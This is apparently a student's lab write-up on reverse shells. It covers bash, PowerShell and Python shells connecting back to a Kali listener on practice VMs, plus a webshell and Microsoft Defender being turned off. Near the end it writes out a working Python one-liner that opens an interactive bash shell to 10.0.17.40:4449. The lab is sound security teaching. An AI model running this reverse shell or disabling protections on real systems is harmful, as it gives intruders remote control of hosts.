# Assignment Overview

For this assignment, we played around with some reverse shells through bash, powershell, and python!

# Sites Used
* [python reverse shell](https://www.golinuxcloud.com/create-reverse-shell-cheat-sheet/)

# Assignment Procedure
A reverse shell occurs when we convince the target to connect to the attacker.  This vastly simplifies command and control because firewall egress rules are nearly always more permissive than ingress rules.  Even so, Windows 10 will present us with a problem.

In the spirit of living off the land, we will spend some time using target native tools (as opposed to uploading or installing nc on the target) to create a command and control channel between the target and kali.  The "target" is not actually a pen testing target but just a generic Rocky 8.5 Linux server that we can practice on.  Some exercises will leverage our previously exploited systems.

## Bash Reverse Shell on Linux
First, I logged into sec335-rocky(10.0.17.200) from kali using ssh and my cyber.local credentials:

<img width="751" height="149" alt="image" src="https://github.com/user-attachments/assets/cd764676-6acc-4263-baf7-311ee1a3d687" />

I took note of my eth0 IP address on my kali vm (10.0.17.40), and create an nc listener on 4449/tcp:

`nc -nlvp 4449`

On rocky, I used a native bash reverse shell to connect back to my listener and interacted with sec335-rocky over my kali nc session:

<img width="1697" height="485" alt="image" src="https://github.com/user-attachments/assets/48d971c3-f5c1-4fdd-b8d8-0bf603d79e47" />

<img width="838" height="582" alt="image" src="https://github.com/user-attachments/assets/d0659056-544e-4572-80b2-81f4af990865" />

## Traffic Analysis of Bash Reverse Shell
Running Wireshark, I created a capture filter on 4449/tcp and captured a command or two entered through the nc session:

<img width="999" height="718" alt="image" src="https://github.com/user-attachments/assets/ea2b55fc-1876-416c-8a55-c71b05844e9a" />

Now to try this out on Pippin! I leveraged an uploaded webshell on pippin to run a similar command and connected back to a listener. I used `webshell.php` via web browser and executed the following command to connect:

<img width="489" height="229" alt="image" src="https://github.com/user-attachments/assets/fca9af28-4b8a-43fd-9c44-7c9399145ee3" />

I am now connected via my listener! I can execute commands as so:

<img width="685" height="492" alt="image" src="https://github.com/user-attachments/assets/6b3ea1a2-8fa9-4ce1-86c3-25afb6e44539" />

## Windows Powershell Reverse Shell
I ran the following command on my windows VM via cmd.exe, changing the ATTACKERIP and ATTACKERPORT to the eth0 IP on kali and port I assigned to a nc listener.

<img width="1342" height="292" alt="image" src="https://github.com/user-attachments/assets/60999f0d-40ce-4403-ba08-9e0765e4353c" />

Hmmm... I believe it is being blocked by Microsoft Defender. Let's fix that!

## Microsoft Defender to the Rescue
I turned off AV protection by navigating to Windows Security and turning off Real-time protection. Let's see if that fixed anything!

<img width="713" height="265" alt="image" src="https://github.com/user-attachments/assets/059e9af6-f3bf-4e17-9da7-58a1b8e9ea5a" />

Yup! Listening on Kali!

<img width="1074" height="619" alt="image" src="https://github.com/user-attachments/assets/a170e7c6-0069-43d9-82bc-08e46f25a290" />

## Creating a python3 reverse shell
Lastly, I want to create a python3 reverse shell on one of the linux targets.

python3 -c 'import socket,subprocess,os; s=socket.socket(socket.AF_INET,socket.SOCK_STREAM); v_ip="10.0.17.40";
s.connect((v_ip,4449)); os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2); v_shell_path="/usr/bin/bash";v_shell_value="-i"; p=subprocess.call([v_shell_path,v_shell_value]);'

<img width="1691" height="336" alt="image" src="https://github.com/user-attachments/assets/37dae558-b3dc-47da-8d78-dd64c0985f7f" />

Yay! It works!

**this concludes my work for this lab!**

### Reflection
* I had some trouble connecting to the sec335-rocky VM via my credentials, but I found workarounds by working within pippin and bios instead!